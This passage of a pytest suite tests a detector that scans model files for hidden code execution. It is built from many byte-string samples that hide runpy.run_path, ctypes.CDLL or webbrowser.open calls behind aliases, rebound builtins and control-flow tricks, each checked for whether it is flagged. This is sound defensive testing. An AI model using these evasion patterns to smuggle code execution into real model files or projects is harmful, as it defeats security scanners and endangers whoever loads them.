            b"\x00\xffimport runpy as rp\n", b"runner = rp.run_path; " + nested_literal + b"\n(runner)('payload.py')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_detects_parenthesized_priority_alias_across_retained_boundary(self) -> None:
        detector = JITScriptDetector()
        leading_blocks = _benign_snippet_preamble()
        import_line = b"from runpy import run_path as runner\n"
        boundary_padding_length = (
            jit_script_module._MAX_PRIORITY_EMBEDDED_PYTHON_SNIPPET_BYTES - len(import_line) - len(b"(\n")
        )
        boundary_padding = b"#" + b"x" * (boundary_padding_length - 2) + b"\n"
        trailing_padding = _priority_snippet_padding()
        source = (
            b"\x00\xff"
            + leading_blocks
            + import_line
            + boundary_padding
            + b"(\n runner\n)('payload.py')\n"
            + trailing_padding
        )

        findings = detector.scan_model(source, "pytorch", "payload.bin")

        assert (
            len(import_line + boundary_padding + b"(\n")
            == jit_script_module._MAX_PRIORITY_EMBEDDED_PYTHON_SNIPPET_BYTES
        )
        assert any(
            f.type == "code_execution_pattern" and f.pattern == "Dynamic module execution detected" for f in findings
        )

    def test_scan_model_ignores_late_parenthesized_priority_alias_argument(self) -> None:
        leading_blocks = _benign_snippet_preamble()
        source = _padded_source(b"\x00\xff" + leading_blocks + b"import runpy as rp\n", b"print((rp))\n")

        assert "Dynamic module execution detected" not in _execution_patterns(source)

    @pytest.mark.parametrize("call", [b"(\n runner\n)('safe')\n", b"runner \\\n('safe')\n"])
    def test_scan_model_preserves_visible_safe_rebind_before_late_continued_alias_call(self, call: bytes) -> None:
        leading_blocks = _benign_snippet_preamble()
        source = _padded_source(
            b"\x00\xff" + leading_blocks + b"from runpy import run_path as runner\n", b"runner = print\n" + call
        )

        assert "Dynamic module execution detected" not in _execution_patterns(source)

    def test_scan_model_preserves_visible_safe_module_rebind_before_late_parenthesized_call(self) -> None:
        leading_blocks = _benign_snippet_preamble()
        source = _padded_source(
            b"\x00\xff" + leading_blocks + b"import runpy as rp\n", b"rp = object()\n" + b"((rp).run_path)('safe')\n"
        )

        assert "Dynamic module execution detected" not in _execution_patterns(source)

    @pytest.mark.parametrize("safe_rebind", [b"runner = (\n    print\n)\n", b"runner = \\\n    print\n"])
    def test_scan_model_preserves_multiline_safe_rebind_before_late_parenthesized_call(
        self, safe_rebind: bytes
    ) -> None:
        leading_blocks = _benign_snippet_preamble()
        source = _padded_source(
            b"\x00\xff" + leading_blocks + b"from runpy import run_path as runner\n",
            safe_rebind + b"(runner)('safe')\n",
        )

        assert "Dynamic module execution detected" not in _execution_patterns(source)

    def test_scan_model_detects_late_parenthesized_alias_restored_after_visible_safe_rebind(self) -> None:
        leading_blocks = _benign_snippet_preamble()
        source = _padded_source(
            b"\x00\xff" + leading_blocks + b"from runpy import run_path as runner\n",
            b"original = runner\n" + b"runner = print\n" + b"runner = original\n" + b"(runner)('payload.py')\n",
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    @pytest.mark.parametrize(
        ("late_state", "expect_finding"),
        [
            (
                b"original = runner\nrunner = original\noriginal = print\n(runner)('payload.py')\n",
                True,
            ),
            (
                b"original = print\nrunner = original\noriginal = runner\n(runner)('safe')\n",
                False,
            ),
        ],
    )
    def test_scan_model_resolves_late_parenthesized_alias_dependencies_at_rebind_time(
        self, late_state: bytes, expect_finding: bool
    ) -> None:
        _assert_late_alias_rebind_detection(late_state, expect_finding)

    def test_scan_model_ignores_passive_alias_members_before_late_parenthesized_call(self) -> None:
        leading_blocks = _benign_snippet_preamble()
        passive_members = b"".join(f"rp.mark_{index} = {index}\n".encode() for index in range(8))
        source = _padded_source(
            b"\x00\xff" + leading_blocks + b"import runpy as rp\n", passive_members + b"((rp).run_path)('payload.py')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_preserves_safe_member_overwrite_after_passive_alias_members(self) -> None:
        leading_blocks = _benign_snippet_preamble()
        passive_members = b"".join(f"rp.mark_{index} = {index}\n".encode() for index in range(8))
        source = _padded_source(
            b"\x00\xff" + leading_blocks + b"import runpy as rp\n",
            passive_members + b"rp.run_path = print\n" + passive_members + b"((rp).run_path)('safe')\n",
        )

        assert "Dynamic module execution detected" not in _execution_patterns(source)

    @pytest.mark.parametrize(
        ("late_state", "expect_finding"),
        [
            (b"if False:\n    runner = print\n(runner)('payload.py')\n", True),
            (b"if False:\n    # inert\n    runner = print\n(runner)('payload.py')\n", True),
            (b"if True:\n    runner = print\n(runner)('safe')\n", False),
            (b"if True:\n    # inert\n    runner = print\n(runner)('safe')\n", False),
        ],
    )
    def test_scan_model_handles_constant_guarded_late_alias_rebindings(
        self, late_state: bytes, expect_finding: bool
    ) -> None:
        _assert_late_alias_rebind_detection(late_state, expect_finding)

    @pytest.mark.parametrize(
        ("guard", "expect_finding"),
        [(b"False", False), (b"True", True), (b"enabled", True)],
    )
    def test_scan_model_honors_guarded_forwarded_runpy_alias_after_priority_window(
        self,
        guard: bytes,
        expect_finding: bool,
    ) -> None:
        detector = JITScriptDetector()
        padding = _priority_snippet_padding()
        source = (
            b"\x00\xffimport runpy\n"
            + b"if "
            + guard
            + b":\n    runner = runpy.run_path\nrunner('payload.py')\n"
            + padding
        )

        findings = detector.scan_model(source, "pytorch", "payload.bin")
        has_dynamic_finding = any(
            finding.type == "code_execution_pattern" and finding.pattern == "Dynamic module execution detected"
            for finding in findings
        )

        assert has_dynamic_finding is expect_finding

    def test_scan_model_detects_constant_guarded_late_alias_restore(self) -> None:
        leading_blocks = _benign_snippet_preamble()
        source = _padded_source(
            b"\x00\xff"
            + leading_blocks
            + b"from runpy import run_path as runner\n"
            + b"original = runner\n"
            + b"runner = print\n",
            b"if True:\n    runner = original\n(runner)('payload.py')\n",
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    @pytest.mark.parametrize(
        "restore",
        [
            b"if False:\n    pass\nelse:\n    runner = original\n",
            b"if True:\n    if True:\n        runner = original\n",
        ],
    )
    def test_scan_model_detects_compound_late_alias_restore(self, restore: bytes) -> None:
        leading_blocks = _benign_snippet_preamble()
        source = _padded_source(
            b"\x00\xff"
            + leading_blocks
            + b"from runpy import run_path as runner\n"
            + b"original = runner\nrunner = print\n",
            restore + b"(runner)('payload.py')\n",
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    @pytest.mark.parametrize(
        "late_state",
        [
            b"runner = rp.run_path if False else print\n(runner)('safe')\n",
            b"runner = print if 1 else rp.run_path\n(runner)('safe')\n",
            b"runner = rp.run_path and print\n(runner)('safe')\n",
            b"runner = True or rp.run_path\n(runner)('safe')\n",
            b"runner = print or rp.run_path\n(runner)('safe')\n",
            b"original = runner\nrunner = print\nif False:\n    if True:\n"
            + b"        runner = original\n(runner)('safe')\n",
            b"original = runner\nrunner = print\nif True:\n    pass\nelse:\n    runner = original\n(runner)('safe')\n",
            b"original = runner\nrunner = print\nif 1:\n    pass\nelse:\n    runner = original\n(runner)('safe')\n",
            b"original = runner\nrunner = print\nif False:\n    pass\nelif True:\n    pass\nelse:\n"
            + b"    runner = original\n(runner)('safe')\n",
            b"original = runner\nrunner = print\nif 'enabled':\n    pass\nelse:\n"
            + b"    runner = original\n(runner)('safe')\n",
            b"original = runner\nrunner = print\nif True:\n    pass\nelif False:\n    pass\nelse:\n"
            + b"    runner = original\n(runner)('safe')\n",
            b"if globals().get('enabled'):\n    runner = print\nelif True:\n    runner = print\n(runner)('safe')\n",
            b"getattr(object=rp, name='run_path')('safe')\n",
        ],
    )
    def test_scan_model_preserves_definitely_safe_late_conditional_alias_state(self, late_state: bytes) -> None:
        source = _padded_source(b"\x00\xffimport runpy as rp\nfrom runpy import run_path as runner\n", late_state)

        assert "Dynamic module execution detected" not in _execution_patterns(source)

    @pytest.mark.parametrize(
        "late_state",
        [
            b"enabled = True\nrunner = rp.run_path if enabled else print\n"
            + b"if globals().get('safe'):\n    runner = print\n(runner)('payload.py')\n",
            b"from runpy import run_path as runner\nif globals().get('enabled'):\n    pass\n"
            + b"elif True:\n    runner = print\n(runner)('payload.py')\n",
            (
                b"from runpy import run_path as runner\noriginal = runner\nif globals().get('safe'):\n"
                + b"    runner = print\n    if globals().get('restore'):\n        runner = original\n"
                + b"else:\n    runner = print\n(runner)('payload.py')\n"
            ),
            b"from runpy import run_path as runner\nprint = runner\nif globals().get('enabled'):\n"
            + b"    runner = print\nelse:\n    runner = print\n(runner)('payload.py')\n",
            b"\x00\xfffrom runpy import run_path as runner\nprint = runner\nif globals().get('enabled'):\n"
            + b"    runner = print\nelse:\n    runner = print\n(runner)('payload.py')\n",
        ],
    )
    def test_scan_model_detects_late_alias_after_uncertain_safe_overwrite(self, late_state: bytes) -> None:
        source = _padded_source(b"\x00\xffimport runpy as rp\n", late_state)
        assert "Dynamic module execution detected" in _execution_patterns(source)

    @pytest.mark.parametrize(
        "late_state",
        [
            b"import builtins\nbuiltins.print = False\nrunner = print or rp.run_path\n(runner)('payload.py')\n",
            b"import builtins\nvars(builtins)['print'] = False\n"
            + b"runner = print or rp.run_path\n(runner)('payload.py')\n",
            b"import builtins\nvars(builtins).update({'print': False})\n"
            + b"runner = print or rp.run_path\n(runner)('payload.py')\n",
            b"import builtins\nvars(builtins)['pri' + 'nt'] = False\n"
            + b"runner = print or rp.run_path\n(runner)('payload.py')\n",
            b"import builtins\nvars(builtins).update(**{'print': False})\n"
            + b"runner = print or rp.run_path\n(runner)('payload.py')\n",
            b"from runpy import run_path as runner\nFalse and (runner := print)\n(runner)('payload.py')\n",
            (
                b"from runpy import run_path as runner\nclass Broken:\n"
                b"    def __enter__(self):\n        raise RuntimeError()\n"
                b"    def __exit__(self, *args):\n        return False\n"
                b"try:\n    with Broken() as runner:\n        pass\n"
                b"except RuntimeError:\n    pass\n(runner)('payload.py')\n"
            ),
        ],
    )
    def test_scan_model_detects_late_alias_after_non_executed_safe_shadow(self, late_state: bytes) -> None:
        source = _padded_source(b"\x00\xffimport runpy as rp\n", late_state)
        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_detects_retained_alias_after_raising_late_with_shadow(self) -> None:
        late_state = (
            b"class Broken:\n    def __enter__(self):\n        raise RuntimeError()\n"
            b"    def __exit__(self, *args):\n        return False\n"
            b"try:\n    with Broken() as runner:\n        pass\n"
            b"except RuntimeError:\n    pass\n(runner)('payload.py')\n"
        )
        source = _padded_source(b"\x00\xfffrom runpy import run_path as runner\n", late_state)

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_detects_forwarded_late_ctypes_attribute_load(self) -> None:
        source = _padded_source(b"\x00\xffimport ctypes as c\n", b"loader = c.cdll\nloader.msvcrt\n")

        assert "Native library loading detected" in _execution_patterns(source)

    @pytest.mark.parametrize(
        ("prefix", "late_state", "expected_pattern"),
        [
            _webbrowser_alias_case(
                b"import builtins\nvars(builtins)['pri' + 'nt'] = False\n"
                b"opener = print or wb.open\nopener('https://example.invalid')\n",
            ),
            _webbrowser_alias_case(
                b"import builtins\nvars(builtins).update(**{'print': False})\n"
                b"opener = print or wb.open\nopener('https://example.invalid')\n",
            ),
            _ctypes_alias_case(
                b"import builtins\nvars(builtins)['pri' + 'nt'] = False\n"
                b"loader = print or c.CDLL\nloader('libpayload.so')\n",
            ),
            _ctypes_alias_case(
                b"import builtins\nvars(builtins).update(**{'print': False})\n"
                b"loader = print or c.CDLL\nloader('libpayload.so')\n",
            ),
            _ctypes_alias_case(
                b"import builtins as b\nfor b.print in [False]:\n    pass\n"
                b"loader = print or c.CDLL\nloader('libpayload.so')\n",
            ),
            _ctypes_alias_case(
                b"import builtins as b\nns = b.vars(b)\nupdate = ns.update\n"
                b"update({'print': False})\nloader = print or c.CDLL\nloader('libpayload.so')\n",
            ),
        ],
    )
    def test_scan_model_detects_boolean_fallback_after_static_builtin_mapping_mutation(
        self, prefix: bytes, late_state: bytes, expected_pattern: str
    ) -> None:
        source = _padded_source(b"\x00\xff" + prefix, late_state)
        assert expected_pattern in _execution_patterns(source)

    @pytest.mark.parametrize(
        ("prefix", "late_state", "unexpected_pattern"),
        [
            (
                b"import runpy as rp\n",
                b"runner = print or rp.run_path\nrunner('safe')\n",
                "Dynamic module execution detected",
            ),
            _webbrowser_alias_case(
                b"opener = print or wb.open\nopener('https://example.invalid')\n",
            ),
            _ctypes_alias_case(
                b"loader = print or c.CDLL\nloader('libpayload.so')\n",
            ),
        ],
    )
    def test_scan_model_preserves_safe_boolean_fallback_after_builtin_restore(
        self, prefix: bytes, late_state: bytes, unexpected_pattern: str
    ) -> None:
        state = (
            b"import builtins\noriginal = builtins.print\n"
            b"vars(builtins)['print'] = False\nvars(builtins).update({'print': original})\n"
        )
        source = _padded_source(b"\x00\xff" + prefix, state + late_state)

        assert unexpected_pattern not in _execution_patterns(source)

    @pytest.mark.parametrize(
        ("prefix", "late_state", "unexpected_pattern"),
        [
            _webbrowser_alias_case(
                b"wb.open = print\nopener = wb.open\nopener('safe')\n",
            ),
            _ctypes_alias_case(
                b"c.CDLL = print\nloader = c.CDLL\nloader('safe')\n",
            ),
            _ctypes_alias_case(
                b"c.cdll = print\nloader = c.cdll\nloader.msvcrt\n",
            ),
            *_safe_webbrowser_calls(
                b"vars(wb).update(open=print)\n",
                b"setattr(wb, 'open', print)\n",
            ),
            *_safe_cdll_calls(
                b"c.__dict__['CDLL'] = print\n",
                b"vars(c).update(CDLL=print)\n",
                b"import builtins as b\nb.vars(c).update(CDLL=print)\n",
                b"import builtins as b\nfor b.setattr in []:\n    pass\nb.setattr(c, 'CDLL', print)\n",
                b"import builtins as b\nfor b.list in ():\n    pass\n"
                b"list(c.__dict__.update(CDLL=print) for _ in [0])\n",
            ),
            *_safe_webbrowser_calls(
                b"wb.__dict__.update({'open': print})\n",
                b"vars(wb).update(**{'open': print})\n",
            ),
            *_safe_cdll_calls(
                b"c.__dict__.__setitem__('CDLL', print)\n",
                b"dict.update(c.__dict__, CDLL=print)\n",
                b"dict.update(c.__dict__, [('CDLL', print)])\n",
                b"c.__dict__.update([('CDLL', print)])\n",
                b"c.__dict__.__ior__({'CDLL': print})\n",
                b"dict.__ior__(c.__dict__, {'CDLL': print})\n",
                b"c.CDLL = print\ndel c.CDLL\nc.__dict__.setdefault('CDLL', print)\n",
                b"c.CDLL = print\ndel c.CDLL\ndict.setdefault(c.__dict__, 'CDLL', print)\n",
                b"c.CDLL = print\ndel c.__dict__['CDLL']\nc.__dict__.setdefault('CDLL', print)\n",
                b"c.CDLL = print\nc.__dict__.pop('CDLL')\nc.__dict__.setdefault('CDLL', print)\n",
                b"original = c.CDLL\nc.CDLL = print\ndel c.CDLL; c.__dict__.setdefault('CDLL', print)\n",
                b"original = c.CDLL\nc.CDLL = print\ndel c.CDLL\n"
                b"dict.__setitem__(c.__dict__, 'CDLL', print)\nc.__dict__.setdefault('CDLL', original)\n",
                b"c.CDLL = print\ndict.pop(c.__dict__, 'CDLL')\nc.__dict__.setdefault('CDLL', print)\n",
                b"c.CDLL = print\ndelattr(c, 'CDLL')\nc.__dict__.setdefault('CDLL', print)\n",
            ),
            *_safe_webbrowser_calls(
                b"import builtins\nbuiltins.setattr(wb, 'open', print)\n",
                b"wb.__dict__['op' + 'en'] = print\n",
            ),
            _ctypes_alias_case(
                b"vars(c).update(**{'CD' + 'LL': print})\nloader = c.CDLL\nloader('safe')\n",
            ),
            *_safe_webbrowser_calls(
                b"original = wb.open\nwb.open = original\noriginal = print\nwb.open = original\n",
                b"wb.open: object = print\n",
                b"namespace = wb.__dict__\nnamespace.update(open=print)\n",
                b"namespace, unused = wb.__dict__, None\nnamespace.update(open=print)\n",
                b"original = wb.open\ntry:\n    pass\nfinally:\n    wb.open = print\n",
                b"wb.open = print\nwb.open = wb.open\n",
                b"changed = setattr(wb, 'open', print)\n",
                b"original = wb.open\nnamespace = wb.__dict__\nnamespace |= {'open': print}\n",
                b"original = wb.open\ntry:\n    wb.open = print\nexcept Exception:\n    pass\n",
                b"original = wb.open\nfor _ in [0]:\n    wb.open = print\n",
            ),
            (
                b"import webbrowser as wb\nimport builtins\n",
                b"False and setattr(builtins, 'setattr', print)\nbuiltins.setattr(wb, 'open', print)\n"
                b"opener = wb.open\nopener('safe')\n",
                "Web browser launch detected",
            ),
            *_safe_webbrowser_calls(
                b"changed = (setattr(wb, 'open', print) is None)\n",
                b"noop = lambda arg=setattr(wb, 'open', print): arg\n",
                b"def noop(arg: wb.__dict__.update(open=print)):\n    pass\n",
                b"original = wb.open\nFalse and (print := original)\nwb.open = print\n",
                b"False and (setattr := print)\nsetattr(wb, 'open', print)\n",
                b"original = wb.open\nwb.open = print\ntry:\n    raise RuntimeError()\n"
                b"    wb.open = original\nexcept RuntimeError:\n    pass\n",
                b"try:\n    raise RuntimeError()\nexcept RuntimeError:\n    wb.open = print\n",
                b"original = wb.open\nwb.open = print\ntry:\n    1 / 0\n    wb.open = original\n"
                b"except ZeroDivisionError:\n    pass\n",
                b"for _ in [0]:\n    pass\nelse:\n    wb.open = print\n",
                b"original = wb.open\nwb.open = print\nwhile False:\n    wb.open = original\n",
                b"try:\n    raise FileNotFoundError()\nexcept OSError:\n    wb.open = print\n",
            ),
            _ctypes_alias_case(
                b"try:\n    raise PermissionError()\nexcept OSError:\n    c.CDLL = print\n"
                b"loader = c.CDLL\nloader('safe')\n",
            ),
            _webbrowser_alias_case(
                b"list(wb.__dict__.update(open=print) for _ in [0])\nopener = wb.open\nopener('safe')\n",
            ),
            *_safe_cdll_calls(
                b"sorted(c.__dict__.update(CDLL=print) for _ in [0])\n",
                b"for _ in [0]:\n    try:\n        raise RuntimeError()\n    except RuntimeError:\n        pass\n"
                b"    c.CDLL = print\n",
                b"if c.__dict__.update(CDLL=print) is None:\n    pass\n",
            ),
            (
                b"import ctypes as c\nimport builtins\n",
                b"builtins.list(c.__dict__.update(CDLL=print) for _ in [0])\nloader = c.CDLL\nloader('safe')\n",
                "Native library loading detected",
            ),
            (
                b"import ctypes as c\nimport builtins as b\n",
                b"b.list(c.__dict__.update(CDLL=print) for _ in [0])\nloader = c.CDLL\nloader('safe')\n",
                "Native library loading detected",
            ),
            *_safe_cdll_calls(
                b"RuntimeError = ValueError\ntry:\n    raise RuntimeError()\nexcept ValueError:\n    c.CDLL = print\n",
                b"ValueError = RuntimeError\ntry:\n    raise RuntimeError()\nexcept ValueError:\n    c.CDLL = print\n",
                b"try:\n    raise RuntimeError(c.__dict__.update(CDLL=print))\nexcept RuntimeError:\n    pass\n",
            ),
            (
                b"import ctypes as c\nimport contextlib\n",
                b"with (c.__dict__.update(CDLL=print) or contextlib.nullcontext()):\n"
                b"    pass\nloader = c.CDLL\nloader('safe')\n",
                "Native library loading detected",
            ),
            *_safe_cdll_calls(
                b"match c.__dict__.update(CDLL=print):\n    case _:\n        pass\n",
                b"for c.CDLL in [print]:\n    pass\n",
                b"match 0:\n    case 0 if c.__dict__.update(CDLL=print) is None:\n        pass\n",
                b"subject = 0\nmatch subject:\n    case _ if c.__dict__.update(CDLL=print) is None:\n        pass\n",
            ),
            (
                b"import ctypes as c\nimport builtins\n",
                b"builtins.ValueError = RuntimeError\ntry:\n    raise RuntimeError()\nexcept ValueError:\n"
                b"    c.CDLL = print\nloader = c.CDLL\nloader('safe')\n",
                "Native library loading detected",
            ),
            (
                b"import ctypes as c\nimport builtins\n",
                b"list = lambda iterable: None\nlist = builtins.list\n"
                b"list(c.__dict__.update(CDLL=print) for _ in [0])\nloader = c.CDLL\nloader('safe')\n",
                "Native library loading detected",
            ),
            (
                b"import ctypes as c\nimport builtins\n",
                b"for list in [builtins.list]:\n    pass\n"
                b"list(c.__dict__.update(CDLL=print) for _ in [0])\nloader = c.CDLL\nloader('safe')\n",
                "Native library loading detected",
            ),
            _ctypes_alias_case(
                b"import builtins as b\nreal_vars = b.vars\nb.vars = lambda obj: {}\n"
                b"if globals().get('enabled'):\n    real_vars = lambda obj: {}\n"
                b"else:\n    real_vars = lambda obj: {}\n"
                b"real_vars(b).update({'setattr': lambda *args: None})\n"
                b"b.setattr(c, 'CDLL', print)\nloader = c.CDLL\nloader('safe')\n",
            ),
            *_safe_webbrowser_calls(
                b"original = wb.open\nwb.open = print\nfor _ in [0]:\n    continue\n    wb.open = original\n",
                b"for _ in [0]:\n    if False:\n        continue\n    wb.open = print\n",
            ),
            (
                b"import ctypes as c\nimport builtins\nclass Safe:\n"
                b"    @staticmethod\n    def pop(*args, **kwargs):\n        pass\n"
                b"builtins.dict = Safe\nfrom builtins import dict as real_dict\n"
                b"original = c.CDLL\nc.CDLL = print\nreal_dict.pop(c.__dict__, 'CDLL')\n",
                b"c.__dict__.setdefault('CDLL', original)\nloader = c.CDLL\nloader('safe')\n",
                "Native library loading detected",
            ),
            (
                b"import ctypes as c\nclass Safe:\n"
                b"    @staticmethod\n    def pop(*args, **kwargs):\n        pass\n"
                b"real_dict = Safe\nenabled = True\nif enabled:\n"
                b"    from builtins import dict as real_dict\n    real_dict = Safe\n"
                b"original = c.CDLL\nc.CDLL = print\nreal_dict.pop(c.__dict__, 'CDLL')\n",
                b"c.__dict__.setdefault('CDLL', original)\nloader = c.CDLL\nloader('safe')\n",
                "Native library loading detected",
            ),
            *_safe_cdll_calls(
                b"class Safe:\n    @staticmethod\n    def pop(*args, **kwargs):\n        pass\n"
                b"real_dict = Safe\nenabled = True\nif enabled:\n"
                b"    from builtins import dict as real_dict\n    real_dict = Safe\n"
                b"original = c.CDLL\nc.CDLL = print\nreal_dict.pop(c.__dict__, 'CDLL')\n"
                b"c.__dict__.setdefault('CDLL', original)\n",
                b"class Safe:\n    @staticmethod\n    def pop(*args, **kwargs):\n        pass\n"
                b"real_dict = Safe\nenabled = True\nglobals()['enabled'] = False\nif enabled:\n"
                b"    from builtins import dict as real_dict\n"
                b"original = c.CDLL\nc.CDLL = print\nreal_dict.pop(c.__dict__, 'CDLL')\n"
                b"c.__dict__.setdefault('CDLL', original)\n",
                b"class Safe:\n    @staticmethod\n    def pop(*args, **kwargs):\n        pass\n"
                b"real_dict = Safe\nenabled = False\nglobals = lambda: {}\n"
                b"globals()['enabled'] = True\nif enabled:\n    from builtins import dict as real_dict\n"
                b"original = c.CDLL\nc.CDLL = print\nreal_dict.pop(c.__dict__, 'CDLL')\n"
                b"c.__dict__.setdefault('CDLL', original)\n",
                b"class Safe:\n    @staticmethod\n    def pop(*args, **kwargs):\n        pass\n"
                b"real_dict = Safe\nenabled = True\nglobals = lambda: {}\ndel globals\n"
                b"globals()['enabled'] = False\nif enabled:\n    from builtins import dict as real_dict\n"
                b"original = c.CDLL\nc.CDLL = print\nreal_dict.pop(c.__dict__, 'CDLL')\n"
                b"c.__dict__.setdefault('CDLL', original)\n",
                b"class Safe:\n    @staticmethod\n    def pop(*args, **kwargs):\n        pass\n"
                b"real_dict = Safe\nenabled = True\nglobals()['globals'] = lambda: {}\ndel globals\n"
                b"globals()['enabled'] = False\nif enabled:\n    from builtins import dict as real_dict\n"
                b"original = c.CDLL\nc.CDLL = print\nreal_dict.pop(c.__dict__, 'CDLL')\n"
                b"c.__dict__.setdefault('CDLL', original)\n",
            ),
        ],
    )
    def test_scan_model_preserves_safe_late_typed_member_overwrite(
        self, prefix: bytes, late_state: bytes, unexpected_pattern: str
    ) -> None:
        source = _padded_source(b"\x00\xff" + prefix, late_state)

        assert unexpected_pattern not in _execution_patterns(source)

    @pytest.mark.parametrize(
        ("prefix", "late_state", "expected_pattern"),
        [
            _webbrowser_alias_case(
                b"opener = wb.open\nwb.open = print\nopener('https://example.invalid')\n",
            ),
            _ctypes_alias_case(
                b"loader = c.CDLL\nc.CDLL = print\nloader('libpayload.so')\n",
            ),
            _ctypes_alias_case(
                b"loader = c.cdll\nc.cdll = print\nloader.msvcrt\n",
            ),
            _webbrowser_alias_case(
                b"original = wb.open\nwb.open = print\nwb.open = original\n"
                b"opener = wb.open\nopener('https://example.invalid')\n",
            ),
            _ctypes_alias_case(
                b"original = c.CDLL\nc.CDLL = print\nc.CDLL = original\nloader = c.CDLL\nloader('libpayload.so')\n",
            ),
            _webbrowser_alias_case(
                b"original = wb.open\nprint = original\nwb.open = print\n"
                b"opener = wb.open\nopener('https://example.invalid')\n",
            ),
            _ctypes_alias_case(
                b"original = c.CDLL\nprint = original\nc.CDLL = print\nloader = c.CDLL\nloader('libpayload.so')\n",
            ),
            *_dangerous_webbrowser_calls(
                b"original = wb.open\nsetattr = print\nsetattr(wb, 'open', print)\n",
                b"import builtins\noriginal = wb.open\nbuiltins.setattr = print\nsetattr(wb, 'open', print)\n",
                b"False and vars(wb).update(open=print)\n",
            ),
            _ctypes_alias_case(
                b"False and c.__dict__.__setitem__('CDLL', print)\nloader = c.CDLL\nloader('libpayload.so')\n",
            ),
            *_dangerous_webbrowser_calls(
                b"noop = lambda: vars(wb).update(open=print)\n",
                b"import builtins\noriginal = wb.open\nwb.open = print\nbuiltins.setattr(wb, 'open', original)\n",
                b"original = wb.open\nwb.open = print\nwb.__dict__['op' + 'en'] = original\n",
            ),
            *_dangerous_cdll_calls(
                b"original = c.CDLL\nc.CDLL = print\nvars(c).update(**{'CD' + 'LL': original})\n",
                b"original = c.CDLL\nc.CDLL = print\nc.__dict__.update([('CDLL', original)])\n",
                b"original = c.CDLL\nc.CDLL = print\ndict.update(c.__dict__, [('CDLL', original)])\n",
                b"original = c.CDLL\nc.CDLL = print\nc.__dict__.__ior__({'CDLL': original})\n",
                b"original = c.CDLL\nc.CDLL = print\ndict.__ior__(c.__dict__, {'CDLL': original})\n",
                b"original = c.CDLL\nc.CDLL = print\ndel c.CDLL\nc.__dict__.setdefault('CDLL', original)\n",
                b"original = c.CDLL\nc.CDLL = print\ndel c.CDLL\ndict.setdefault(c.__dict__, 'CDLL', original)\n",
                b"original = c.CDLL\nc.CDLL = print\ndel c.__dict__['CDLL']\nc.__dict__.setdefault('CDLL', original)\n",
                b"original = c.CDLL\nc.CDLL = print\nc.__dict__.pop('CDLL')\nc.__dict__.setdefault('CDLL', original)\n",
                b"original = c.CDLL\nc.CDLL = print\ndel c.CDLL\nput = c.__dict__.setdefault\nput('CDLL', original)\n",
                b"original = c.CDLL\nc.CDLL = print\ndel c.CDLL; c.__dict__.setdefault('CDLL', original)\n",
                b"original = c.CDLL\nc.CDLL = print\ndict.__setitem__(c.__dict__, 'CDLL', original)\n",
                b"original = c.CDLL\nc.CDLL = print\nrestore = c.__dict__.update\nrestore(CDLL=original)\n",
                b"original = c.CDLL\nc.CDLL = print\nput = c.__dict__.__setitem__\nput('CDLL', original)\n",
                b"original = c.CDLL\nc.CDLL = print\ndel vars(c)['CDLL']\nvars(c).setdefault('CDLL', original)\n",
                b"original = c.CDLL\nc.CDLL = print\ndel c.CDLL\nput = dict.setdefault\n"
                b"put(c.__dict__, 'CDLL', original)\n",
            ),
            _webbrowser_alias_case(
                b"original = wb.open\nwb.open = print\nput = wb.__dict__.__setitem__\n"
                b"put('open', original)\nopener = wb.open\nopener('https://example.invalid')\n",
            ),
            *_dangerous_cdll_calls(
                b"original = c.CDLL\nc.CDLL = print\ndict.pop(c.__dict__, 'CDLL')\n"
                b"c.__dict__.setdefault('CDLL', original)\n",
                b"original = c.CDLL\nc.CDLL = print\ndict.__delitem__(c.__dict__, 'CDLL')\n"
                b"c.__dict__.setdefault('CDLL', original)\n",
                b"original = c.CDLL\nc.CDLL = print\nremove = c.__dict__.pop\nremove('CDLL')\n"
                b"c.__dict__.setdefault('CDLL', original)\n",
                b"original = c.CDLL\nc.CDLL = print\nremove = vars(c).pop\nremove('CDLL')\n"
                b"c.__dict__.setdefault('CDLL', original)\n",
                b"original = c.CDLL\nc.CDLL = print\nremove = dict.pop\nremove(c.__dict__, 'CDLL')\n"
                b"c.__dict__.setdefault('CDLL', original)\n",
                b"original = c.CDLL\nc.CDLL = print\ndelattr(c, 'CDLL')\nc.__dict__.setdefault('CDLL', original)\n",
            ),
            *[
                (
                    prefix,
                    b"c.__dict__.setdefault('CDLL', original)\nloader = c.CDLL\nloader('libpayload.so')\n",
                    "Native library loading detected",
                )
                for prefix in (
                    b"import ctypes as c\noriginal = c.CDLL\nc.CDLL = print\ndict.pop(c.__dict__, 'CDLL')\n",
                    b"import ctypes as c\nimport builtins\noriginal = c.CDLL\nc.CDLL = print\n"
                    b"builtins.dict.pop(c.__dict__, 'CDLL')\n",
                    b"import ctypes as c\nimport builtins\noriginal = c.CDLL\nc.CDLL = print\n"
                    b"builtins.dict.__delitem__(c.__dict__, 'CDLL')\n",
                    b"import ctypes as c\nimport builtins\noriginal = c.CDLL\nc.CDLL = print\n"
                    b"real_dict = builtins.dict\nreal_dict.pop(c.__dict__, 'CDLL')\n",
                    b"import ctypes as c\nimport builtins\noriginal = c.CDLL\nc.CDLL = print\n"
                    b"real_dict = builtins.dict\nreal_dict.__delitem__(c.__dict__, 'CDLL')\n",
                    b"import ctypes as c\nimport builtins\noriginal = c.CDLL\nc.CDLL = print\n"
                    b"real_dict = builtins.dict\nremove = real_dict.pop\nremove(c.__dict__, 'CDLL')\n",
                    b"import ctypes as c\nfrom builtins import dict as real_dict\n"
                    b"original = c.CDLL\nc.CDLL = print\nreal_dict.pop(c.__dict__, 'CDLL')\n",
                    b"import ctypes as c\nfrom builtins import (\n    dict as real_dict,\n)\n"
                    b"original = c.CDLL\nc.CDLL = print\nreal_dict.pop(c.__dict__, 'CDLL')\n",
                    b"import ctypes as c\nfrom builtins import (\n    dict as real_dict,\n    len as spare,\n)\n"
                    b"original = c.CDLL\nc.CDLL = print\nreal_dict.pop(c.__dict__, 'CDLL')\n",
                    b"import ctypes as c\nfrom builtins import dict as real_dict, \\\n    len as spare\n"
                    b"original = c.CDLL\nc.CDLL = print\nreal_dict.pop(c.__dict__, 'CDLL')\n",
